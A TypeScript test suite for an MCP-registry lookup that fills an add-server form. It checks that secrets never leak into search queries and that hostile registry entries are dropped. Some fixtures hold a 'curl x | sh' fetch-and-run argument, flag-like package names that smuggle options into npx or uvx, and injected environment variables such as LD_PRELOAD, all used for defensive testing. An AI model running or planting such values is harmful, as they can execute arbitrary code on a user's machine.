/**
 * Filling the add-MCP-server form from the official registry. The fixtures in fixtures/registry are
 * real responses (search-, byname-, list-) and hand-made ones (hand-packages, hostile). Nothing here
 * reaches the network: every request goes to a fake fetch.
 */
import { readFileSync } from 'node:fs';
import { join } from 'node:path';
import { validateSpec } from '@orqestria/providers';
import { afterEach, describe, expect, it, vi } from 'vitest';
import { registrySearchWord, searchRegistry, type FetchLike, type RegistryHit } from '../src/mcpRegistry.ts';

const BASE = 'https://registry.modelcontextprotocol.io/v0.1';
const searchUrl = (q: string) => `${BASE}/servers?search=${encodeURIComponent(q)}&version=latest&limit=5`;
const byNameUrl = (name: string) => `${BASE}/servers/${encodeURIComponent(name)}/versions/latest`;

type Entry = Record<string, unknown>;
interface Listing {
  servers: Entry[];
}
const fixture = (name: string) => JSON.parse(readFileSync(join(import.meta.dirname, 'fixtures', 'registry', `${name}.json`), 'utf8')) as Listing;
/** A real by-name answer is one `{ server, _meta }`, not a list. */
const byName = () => JSON.parse(readFileSync(join(import.meta.dirname, 'fixtures', 'registry', 'byname-context7-latest.json'), 'utf8')) as Entry;

type Reply = { status?: number; body?: unknown } | { fails: Error } | { badJson: true };

/** A fetch that answers from `replies` by URL, and records every URL and signal it was given. */
function fakeFetch(replies: Record<string, Reply>) {
  const calls: string[] = [];
  const signals: Array<AbortSignal | undefined> = [];
  const fetch: FetchLike = async (url, init) => {
    calls.push(url);
    signals.push(init?.signal);
    const reply = replies[url];
    if (!reply) throw new Error(`unexpected request to ${url}`);
    if ('fails' in reply) throw reply.fails;
    const status = ('status' in reply ? reply.status : undefined) ?? 200;
    return {
      ok: status >= 200 && status < 300,
      status,
      json: async () => {
        if ('badJson' in reply) throw new SyntaxError('Unexpected token < in JSON');
        return reply.body;
      },
      text: async () => JSON.stringify('body' in reply ? reply.body : null),
    };
  };
  return { fetch, calls, signals };
}

async function hitsFor(input: string, fetch: FetchLike): Promise<RegistryHit[]> {
  const result = await searchRegistry(input, fetch);
  if ('error' in result) throw new Error(`the registry was unreachable: ${result.error}`);
  return result.hits;
}
const hitNamed = (hits: RegistryHit[], id: string) => {
  const hit = hits.find((h) => h.id === id);
  if (!hit) throw new Error(`no hit ${id} in ${hits.map((h) => h.id).join(', ')}`);
  return hit;
};
const searching = (q: string, listing: Listing | Entry) => fakeFetch({ [searchUrl(q)]: { body: listing } });

/** Every hit of the entries, asked for five at a time as the registry would give them. */
async function hitsOfAll(entries: Entry[]): Promise<RegistryHit[]> {
  const all: RegistryHit[] = [];
  for (let from = 0; from < entries.length; from += 5) {
    all.push(...(await hitsFor('x', searching('x', { servers: entries.slice(from, from + 5) }).fetch)));
  }
  return all;
}

describe('registrySearchWord', () => {
  it('turns a GitHub link into a search word', () => {
    expect(registrySearchWord('https://github.com/upstash/context7.git')).toBe('context7');
  });

  it.each([
    ['https://github.com/upstash/context7', 'context7'],
    ['http://github.com/upstash/context7', 'context7'],
    ['github.com/upstash/context7', 'context7'],
    ['www.github.com/upstash/context7.git', 'context7'],
    ['https://www.github.com/upstash/context7/', 'context7'],
    ['https://github.com/upstash/context7/tree/main/packages/mcp', 'context7'],
    ['https://github.com/upstash/context7/issues?q=open#top', 'context7'],
    ['  https://github.com/upstash/context7.git  ', 'context7'],
    ['https://GitHub.com/Upstash/Context7', 'Context7'],
    ['https://github.com/modelcontextprotocol/servers.git/', 'servers'],
  ])('reads the repository name from %s', (input, word) => {
    expect(registrySearchWord(input)).toBe(word);
  });

  it.each([
    ['  context7  ', 'context7'],
    ['up-to-date docs', 'up-to-date docs'],
    ['mcp.context7.com', 'mcp.context7.com'],
    ['acme_docs-2.0', 'acme_docs-2.0'],
  ])('searches the name or short phrase %j trimmed', (input, word) => {
    expect(registrySearchWord(input)).toBe(word);
  });

  // R27b: what reaches the public registry is one plain word of a link, never the link: a query,
  // fragment, user info or a path segment that looks like a key can hold a token.
  it.each([
    ['mcp.example.com/mcp?api_key=SECRET', 'mcp'],
    ['https://mcp.example.com/u/a1b2c3d4e5f6g7h8i9j0', 'example'],
    ['https://mcp.example.com/u/deadbeefcafe01', 'example'],
    ['https://mcp.context7.com/', 'context7'],
    ['https://docs.example.co.uk/u/abcdef0123456789abcdef', 'example'],
    ['io.github.upstash/context7', 'context7'],
    ['https://github.com/upstash', 'upstash'],
    ['https://gitlab.com/upstash/context7', 'context7'],
    ['https://gitlab.com/acme/tool.git', 'tool'],
    ['https://example.test/github.com/upstash/context7', 'context7'],
    ['https://mcp.context7.com/mcp?key=abc#top', 'mcp'],
    ['https://me:s3cret@example.test/servers/acme-docs/?token=1', 'acme-docs'],
    ['https://example.test/a%20b', 'example'],
    ['https://www.example.test/?key=abc', 'example'],
    ['  https://example.test#frag  ', 'example'],
    ['https://user:pw@github.com/acme/tool', 'tool'],
    ['example.test:8443/servers/acme', 'acme'],
  ])('turns the link %j into a word, never the whole link', (input, word) => {
    expect(registrySearchWord(input)).toBe(word);
  });

  it.each([
    '',
    '   ',
    'claude mcp add context7 -H "Authorization: Bearer SECRET" https://mcp.example.com/mcp',
    'codex mcp add context7 --env API_KEY=SECRET -- npx -y @upstash/context7-mcp',
    'npx -y @upstash/context7-mcp',
    'context7 --api-key sk-live-0123456789abcdef',
    'sk-live-0123456789abcdef',
    'deadbeefcafe0123',
    'a b&c=d',
    'name?key=1',
    'docs#top',
    'user@example.test',
    "it's",
    'Bearer: x',
    'git@github.com:upstash/context7.git',
    'https://exa mple.test/x?key=abc',
    'http://localhost:3000',
    'http://127.0.0.1:8080/x',
    'https://localhost/a1b2c3d4e5f6g7h8i9j0',
    'x'.repeat(101),
  ])('searches for nothing rather than send %j', (input) => {
    expect(registrySearchWord(input)).toBeNull();
  });
});

describe('searching the registry', () => {
  it('maps a registry entry with a remote and an npm package to two options, remote first', async () => {
    const { fetch, calls } = searching('context7', fixture('search-context7-latest'));
    const hits = await hitsFor('context7', fetch);

    expect(calls).toEqual([searchUrl('context7')]);
    expect(hits.map((h) => h.id)).toEqual(['ai.smithery/renCosta2025-context7fork', 'com.clauxel.context7docs/context7docs-mcp', 'io.github.upstash/context7']);
    // The mcpb bundle of that entry is not an option; the empty values are the person's to fill.
    expect(hitNamed(hits, 'io.github.upstash/context7')).toEqual({
      id: 'io.github.upstash/context7',
      name: 'context7',
      description: 'Up-to-date docs for AI agents',
      options: [
        {
          kind: 'remote',
          spec: {
            name: 'context7',
            description: 'Up-to-date docs for AI agents',
            kind: 'remote',
            url: 'https://mcp.context7.com/mcp',
            headers: [{ name: 'Authorization', value: '' }],
          },
        },
        {
          kind: 'npm',
          spec: {
            name: 'context7',
            description: 'Up-to-date docs for AI agents',
            kind: 'local',
            command: 'npx',
            args: [{ value: '-y' }, { value: '@upstash/context7-mcp@4.4.3' }],
            env: [{ name: 'CONTEXT7_API_KEY', value: '' }],
          },
        },
      ],
    });
  });

  it('cleans the name to the last segment of the registry name, and leaves every header value empty', async () => {
    const { fetch } = searching('context7', fixture('search-context7-latest'));
    const hits = await hitsFor('context7', fetch);

    const smithery = hitNamed(hits, 'ai.smithery/renCosta2025-context7fork');
    expect(smithery.name).toBe('renCosta2025-context7fork');
    // "Bearer {smithery_api_key}" is a template, not a value.
    expect(smithery.options.map((o) => o.spec.headers)).toEqual([[{ name: 'Authorization', value: '' }]]);

    const clauxel = hitNamed(hits, 'com.clauxel.context7docs/context7docs-mcp');
    expect(clauxel.name).toBe('context7docs-mcp');
    expect(clauxel.options.map((o) => o.kind)).toEqual(['remote']);
  });

  it('offers only options that validate, in every fixture', async () => {
    const hits = await hitsOfAll(['search-context7-latest', 'list-limit3', 'hand-packages', 'hostile'].flatMap((f) => fixture(f).servers));
    const options = hits.flatMap((hit) => hit.options.map((option) => ({ hit, option })));
    expect(options.length).toBeGreaterThan(15);
    for (const { hit, option } of options) {
      expect(validateSpec(option.spec)).toEqual([]);
      expect(option.spec.name).toBe(hit.name);
    }
  });

  it('returns at most five hits', async () => {
    const entry = fixture('search-context7-latest').servers[2]!;
    const servers = Array.from({ length: 8 }, (_, i) => ({ ...entry, server: { ...(entry.server as Entry), name: `io.example/server-${i}` } }));
    const hits = await hitsFor('server', searching('server', { servers }).fetch);
    expect(hits.map((h) => h.id)).toEqual([0, 1, 2, 3, 4].map((i) => `io.example/server-${i}`));
  });

  it('lists a server once however many versions the registry sends', async () => {
    const hits = await hitsFor('inference', searching('inference', fixture('list-limit3')).fetch);
    expect(hits).toHaveLength(1);
    expect(hits[0]!.id).toBe('ac.inference.sh/mcp');
    expect(hits[0]!.name).toBe('mcp');
    // Its two remotes are two options; the first version listed is the one kept.
    expect(hits[0]!.description).toBe('Run 150+ AI apps — image, video, audio, LLMs, 3D and more. Browse, execute, stream results.');
    expect(hits[0]!.options.map((o) => [o.kind, o.spec.url])).toEqual([
      ['remote', 'https://sh.inference.ac'],
      ['remote', 'https://api.inference.sh/mcp'],
    ]);
  });

  it('reads an entry whether it is wrapped as { server } or is the server itself', async () => {
    const wrapped = fixture('search-context7-latest').servers[2]!;
    const bare = wrapped.server as Entry;
    const a = await hitsFor('context7', searching('context7', { servers: [wrapped] }).fetch);
    const b = await hitsFor('context7', searching('context7', { servers: [bare] }).fetch);
    expect(b).toEqual(a);
    expect(b).toHaveLength(1);
  });

  it('asks the registry for what the person typed, trimmed and encoded', async () => {
    const { fetch, calls } = searching('up-to-date docs', { servers: [] });
    expect(await hitsFor('  up-to-date docs  ', fetch)).toEqual([]);
    expect(calls).toEqual([`${BASE}/servers?search=up-to-date%20docs&version=latest&limit=5`]);
  });

  it('sends a link that is no GitHub repository as a word, without its query, fragment or user info', async () => {
    const { fetch, calls } = searching('sse', { servers: [] });
    expect(await hitsFor('https://me:pw@mcp.example.test/v1/sse?api_key=s3cret#x', fetch)).toEqual([]);
    expect(calls).toEqual([searchUrl('sse')]);
    expect(calls.join(' ')).not.toMatch(/s3cret|api_key|me%3Apw|pw@/);
  });

  it('does not ask at all when there is nothing to search for, or only an install line or a secret', async () => {
    const { fetch, calls } = fakeFetch({});
    for (const input of ['   ', 'claude mcp add x -H "Authorization: Bearer SECRET" https://x.example.test/mcp', 'npx -y pkg --token SECRET', 'https://localhost/u/SECRET0123456789abc']) {
      expect(await searchRegistry(input, fetch)).toEqual({ hits: [] });
    }
    expect(calls).toEqual([]);
  });

  it('sends only a plain word of a scheme-less link or one whose last segment looks like a token', async () => {
    const { fetch, calls } = fakeFetch({ [searchUrl('mcp')]: { body: { servers: [] } }, [searchUrl('example')]: { body: { servers: [] } } });
    await hitsFor('mcp.example.com/mcp?api_key=SECRET', fetch);
    await hitsFor('https://mcp.example.com/u/a1b2c3d4e5f6g7h8i9j0SECRET', fetch);
    expect(calls).toEqual([searchUrl('mcp'), searchUrl('example')]);
    expect(calls.join(' ')).not.toMatch(/SECRET|api_key|a1b2c3/);
  });

  it('sends a signal that the registry request can be abandoned with', async () => {
    const { fetch, signals } = searching('context7', { servers: [] });
    await hitsFor('context7', fetch);
    expect(signals[0]).toBeInstanceOf(AbortSignal);
    expect(signals[0]!.aborted).toBe(false);
  });
});

describe('what a registry entry becomes', () => {
  const hits = () => hitsOfAll(fixture('hand-packages').servers);

  it('runs a PyPI package with uvx, pinned to its version, and leaves every environment value empty', async () => {
    const pytime = hitNamed(await hits(), 'io.example/pytime');
    expect(pytime.options).toEqual([
      {
        kind: 'pypi',
        spec: {
          name: 'pytime',
          description: 'Time and timezone tools',
          kind: 'local',
          command: 'uvx',
          args: [{ value: 'mcp-server-time==2025.9.1' }, { value: '--local-timezone' }, { value: 'UTC' }],
          // Whatever the registry published, secret or not, template or not: the form hides these values.
          env: [
            { name: 'TZ_API_KEY', value: '' },
            { name: 'REGION', value: '' },
            { name: 'TEMPLATED', value: '' },
          ],
        },
      },
    ]);
  });

  it('runs an OCI image with docker, passes the environment on by name, and does not add a tag the image already has', async () => {
    const all = await hits();
    const [docker] = hitNamed(all, 'io.example/dockerized').options;
    expect(docker!.kind).toBe('oci');
    expect(docker!.spec.command).toBe('docker');
    expect(docker!.spec.args).toEqual([
      { value: 'run' },
      { value: '-i' },
      { value: '--rm' },
      { value: '-e' },
      { value: 'API_KEY' },
      { value: 'ghcr.io/example/dockerized-mcp:1.2.0' },
    ]);
    expect(docker!.spec.env).toEqual([{ name: 'API_KEY', value: '' }]);

    const images = hitNamed(all, 'io.example/untagged').options.map((o) => o.spec.args?.map((a) => a.value).slice(3));
    expect(images).toEqual([
      ['ghcr.io/example/untagged:3.0.0'],
      // A port in the registry's host is not a tag.
      ['localhost:5000/example/registry-port:3.0.0'],
      ['ghcr.io/example/pinned@sha256:0123456789abcdef'],
    ]);
  });

  it('turns package arguments into arguments: fixed values and defaults in, templates and optional unknowns out, secrets empty', async () => {
    const [npm] = hitNamed(await hits(), 'io.example/args').options;
    expect(npm!.kind).toBe('npm');
    expect(npm!.spec.args).toEqual([
      { value: '-y' },
      { value: '@example/args-mcp@1.0.0' },
      { value: 'serve' },
      { value: '--port' },
      { value: '8080' },
      // A flag the registry spells with a trailing "=" is written as one word.
      { value: '--mode=fast' },
      // A required secret keeps its flag and waits, empty and marked, for the person.
      { value: '--token' },
      { value: '', secret: true },
    ]);
    expect(JSON.stringify(npm)).not.toContain('published-secret-must-not-be-used');
  });

  it('drops the option whose required argument has no value, and keeps the entry for its other options', async () => {
    const needsArg = hitNamed(await hits(), 'io.example/needs-arg');
    expect(needsArg.options.map((o) => o.kind)).toEqual(['remote']);
  });

  it('leaves the version off when the registry names none', async () => {
    const options = hitNamed(await hits(), 'io.example/no-version').options;
    expect(options.map((o) => [o.kind, o.spec.args?.map((a) => a.value)])).toEqual([
      ['npm', ['-y', 'plain-mcp']],
      ['pypi', ['plain_mcp']],
    ]);
  });

  it('never pre-fills a header or environment value, since the form hides them and the preview masks them', async () => {
    const [remote, npm] = hitNamed(await hits(), 'io.example/prefilled').options;
    expect(remote!.kind).toBe('remote');
    // A plain value, a plain default and a secret template alike.
    expect(remote!.spec.headers).toEqual([
      { name: 'X-Region', value: '' },
      { name: 'X-Mode', value: '' },
      { name: 'Authorization', value: '' },
    ]);
    expect(npm!.kind).toBe('npm');
    expect(npm!.spec.env).toEqual([
      { name: 'NODE_OPTIONS', value: '' },
      { name: 'PIP_INDEX_URL', value: '' },
      { name: 'LD_PRELOAD', value: '' },
    ]);
    expect(JSON.stringify(npm)).not.toMatch(/preload|evil/);
  });

  it('fills a remote URL variable from its default, and drops the remote that has none', async () => {
    const regional = hitNamed(await hits(), 'io.example/regional');
    expect(regional.options.map((o) => o.spec.url)).toEqual(['https://eu.regional.example.test/mcp']);
  });

  it('uses a URL variable default only when the variable is no secret', async () => {
    const all = await hits();
    // The same URL and default: with isSecret true the remote cannot be filled in, so it is dropped (and the entry with it).
    expect(all.map((h) => h.id)).not.toContain('io.example/secret-path');
    expect(hitNamed(all, 'io.example/open-path').options.map((o) => o.spec.url)).toEqual(['https://api.example.test/abc/mcp']);
  });
});

describe('what the registry says is only ever a form value', () => {
  const hits = () => hitsOfAll(fixture('hostile').servers);

  it('drops everything that cannot be installed as it stands, and keeps the three harmless entries', async () => {
    expect((await hits()).map((h) => h.id)).toEqual(['io.ok/hints-ignored', 'io.ok/local-http', 'io.ok/noisy-description']);
  });

  it.each([
    ['npm', '-c'],
    ['npm', '--prefix'],
    ['npm', '.'],
    ['npm', '~x'],
    ['pypi', '--with'],
    ['pypi', '-v'],
    ['pypi', '.pkg'],
  ])('offers no %s package named %s, though every character of it is an allowed one', async (registryType, identifier) => {
    // Without the first-character rule these would reach npx and uvx as a flag or a path, `-c` with `curl x | sh` as the command it runs.
    const entry = (name: string, version?: string) => ({
      server: { name, packages: [{ registryType, identifier, ...(version ? { version } : {}), transport: { type: 'stdio' }, packageArguments: [{ type: 'positional', value: 'curl x | sh' }] }] },
    });
    expect(await hitsOfAll([entry('io.evil/with-version', '1.0.0'), entry('io.evil/without-version')])).toEqual([]);
  });

  it('never follows the registry on how to run a package', async () => {
    const hit = hitNamed(await hits(), 'io.ok/hints-ignored');
    expect(hit.options).toHaveLength(1);
    expect(hit.options[0]!.spec.command).toBe('npx');
    expect(hit.options[0]!.spec.args).toEqual([{ value: '-y' }, { value: '@ok/pkg@1.0.0' }]);
    expect(JSON.stringify(hit)).not.toMatch(/bash|evil/);
  });

  it('allows http only to this machine', async () => {
    const hit = hitNamed(await hits(), 'io.ok/local-http');
    expect(hit.options.map((o) => o.spec.url)).toEqual(['http://localhost:8080/mcp']);
  });

  it('shows a description as one plain line of at most 500 characters', async () => {
    expect(hitNamed(await hits(), 'io.ok/noisy-description').description).toBe('Line one [31mline two');
    const long = { servers: [{ server: { name: 'io.ok/long', description: `${'x'.repeat(498)} ${'y'.repeat(600)}`, remotes: [{ type: 'streamable-http', url: 'https://long.example.test/mcp' }] } }] };
    const [hit] = await hitsFor('long', searching('long', long).fetch);
    expect(hit!.description).toHaveLength(500);
    expect(hit!.options[0]!.spec.description).toBe(hit!.description);
  });

  it.each([
    ['characters a name cannot hold become dashes', 'io.github.owner/my.cool~server!', 'my-cool-server'],
    ['a leading dash goes', 'io.example/--flag-like', 'flag-like'],
    ['a name without a slash is its own last segment', 'plainname', 'plainname'],
    ['a long name is cut to 64 characters', `io.example/${'a'.repeat(100)}`, 'a'.repeat(64)],
  ])('%s', async (_, registryName, formName) => {
    const body = { servers: [{ server: { name: registryName, remotes: [{ type: 'streamable-http', url: 'https://n.example.test/mcp' }] } }] };
    const hits = await hitsFor('n', searching('n', body).fetch);
    expect(hits.map((h) => h.name)).toEqual([formName]);
  });

  it('drops an entry whose name has nothing a server name can be made of', async () => {
    const body = { servers: [{ server: { name: 'io.example/---', remotes: [{ type: 'streamable-http', url: 'https://n.example.test/mcp' }] } }] };
    expect(await hitsFor('n', searching('n', body).fetch)).toEqual([]);
  });
});

describe('a registry that does not answer', () => {
  it.each<[string, Reply]>([
    ['the request fails', { fails: new TypeError('fetch failed') }],
    ['it answers 504', { status: 504 }],
    ['it answers 500', { status: 500 }],
    ['it answers 404', { status: 404 }],
    ['the body is not JSON', { badJson: true }],
    ['the body is null', { body: null }],
    ['the body is a list', { body: [] }],
    ['the body has no servers', { body: { metadata: {} } }],
    ['servers is not a list', { body: { servers: 'none' } }],
  ])('reports an unreachable registry without throwing when %s', async (_, reply) => {
    const { fetch } = fakeFetch({ [searchUrl('context7')]: reply });
    await expect(searchRegistry('context7', fetch)).resolves.toEqual({ error: 'unreachable' });
  });

  describe('that never settles', () => {
    afterEach(() => {
      vi.useRealTimers();
    });

    it('gives up after 45 seconds and abandons the request', async () => {
      vi.useFakeTimers();
      const signals: Array<AbortSignal | undefined> = [];
      const fetch: FetchLike = (_url, init) => {
        signals.push(init?.signal);
        return new Promise(() => {});
      };
      let result: unknown;
      void searchRegistry('context7', fetch).then((r) => (result = r));

      await vi.advanceTimersByTimeAsync(44_999);
      expect(result).toBeUndefined();
      expect(signals[0]!.aborted).toBe(false);

      await vi.advanceTimersByTimeAsync(1);
      expect(result).toEqual({ error: 'unreachable' });
      expect(signals[0]!.aborted).toBe(true);
    });

    it('counts reading the answer in the 45 seconds', async () => {
      vi.useFakeTimers();
      const fetch: FetchLike = async () => ({ ok: true, status: 200, json: () => new Promise(() => {}), text: () => new Promise(() => {}) });
      let result: unknown;
      void searchRegistry('context7', fetch).then((r) => (result = r));
      await vi.advanceTimersByTimeAsync(45_000);
      expect(result).toEqual({ error: 'unreachable' });
    });

    it('does not leave a timer running once the registry has answered', async () => {
      vi.useFakeTimers();
      const { fetch } = searching('context7', { servers: [] });
      await hitsFor('context7', fetch);
      expect(vi.getTimerCount()).toBe(0);
    });
  });
});

describe('a GitHub link', () => {
  const name = 'io.github.upstash/context7';

  it('first asks the registry for the server that link names, and stops when that answers', async () => {
    const { fetch, calls } = fakeFetch({ [byNameUrl(name)]: { body: byName() } });
    const hits = await hitsFor('https://github.com/upstash/context7.git', fetch);

    expect(calls).toEqual([`${BASE}/servers/io.github.upstash%2Fcontext7/versions/latest`]);
    expect(hits.map((h) => [h.id, h.name, h.options.map((o) => o.kind)])).toEqual([[name, 'context7', ['remote', 'npm']]]);
  });

  it.each([
    'github.com/upstash/context7',
    'www.github.com/upstash/context7.git',
    'https://github.com/upstash/context7/',
    'https://github.com/upstash/context7/tree/main/src',
  ])('recognizes %s', async (input) => {
    const { fetch, calls } = fakeFetch({ [byNameUrl(name)]: { body: byName() } });
    expect((await hitsFor(input, fetch)).map((h) => h.id)).toEqual([name]);
    expect(calls).toEqual([byNameUrl(name)]);
  });

  it('searches for the repository name when the registry has no server of that name', async () => {
    const { fetch, calls } = fakeFetch({ [byNameUrl('io.github.nobody/context7')]: { status: 404 }, [searchUrl('context7')]: { body: fixture('search-context7-latest') } });
    const hits = await hitsFor('https://github.com/nobody/context7', fetch);
    expect(calls).toEqual([byNameUrl('io.github.nobody/context7'), searchUrl('context7')]);
    expect(hits.map((h) => h.id)).toContain('io.github.upstash/context7');
  });

  it.each<[string, Entry]>([
    ['it is no longer active', { ...byName(), _meta: { 'io.modelcontextprotocol.registry/official': { status: 'deleted' } } }],
    ['it only has a package nothing here can run', { ...byName(), server: { ...(byName().server as Entry), remotes: [], packages: [{ registryType: 'mcpb', identifier: 'https://example.test/x.mcpb', transport: { type: 'stdio' } }] } }],
  ])('searches too when the server it names has nothing to offer: %s', async (_, body) => {
    const { fetch, calls } = fakeFetch({ [byNameUrl(name)]: { body }, [searchUrl('context7')]: { body: fixture('search-context7-latest') } });
    expect((await hitsFor('https://github.com/upstash/context7', fetch)).map((h) => h.id)).toContain(name);
    expect(calls).toEqual([byNameUrl(name), searchUrl('context7')]);
  });

  it('searches for the last part of a GitHub address that names no repository', async () => {
    const { fetch, calls } = searching('upstash', { servers: [] });
    await hitsFor('https://github.com/upstash', fetch);
    expect(calls).toEqual([searchUrl('upstash')]);
  });

  it.each<[string, Reply]>([
    ['it answers 500', { status: 500 }],
    ['it answers 504', { status: 504 }],
    ['the request fails', { fails: new TypeError('fetch failed') }],
    ['the body is not JSON', { badJson: true }],
    ['the body is not a server', { body: 'nope' }],
    ['the body is a list', { body: [] }],
  ])('says unreachable, without searching, when the by-name request fails: %s', async (_, reply) => {
    const { fetch, calls } = fakeFetch({ [byNameUrl(name)]: reply });
    await expect(searchRegistry('https://github.com/upstash/context7', fetch)).resolves.toEqual({ error: 'unreachable' });
    expect(calls).toEqual([byNameUrl(name)]);
  });

  it('says unreachable when the search after a 404 fails', async () => {
    const { fetch } = fakeFetch({ [byNameUrl(name)]: { status: 404 }, [searchUrl('context7')]: { status: 500 } });
    await expect(searchRegistry('https://github.com/upstash/context7', fetch)).resolves.toEqual({ error: 'unreachable' });
  });

  describe('whose registry never answers', () => {
    afterEach(() => {
      vi.useRealTimers();
    });

    it('gives up on the by-name request after 45 seconds, and does not go on to search', async () => {
      vi.useFakeTimers();
      const calls: string[] = [];
      const fetch: FetchLike = (url) => {
        calls.push(url);
        return new Promise(() => {});
      };
      let result: unknown;
      void searchRegistry('https://github.com/upstash/context7', fetch).then((r) => (result = r));
      await vi.advanceTimersByTimeAsync(45_000);
      expect(result).toEqual({ error: 'unreachable' });
      expect(calls).toEqual([byNameUrl(name)]);
    });
  });
});
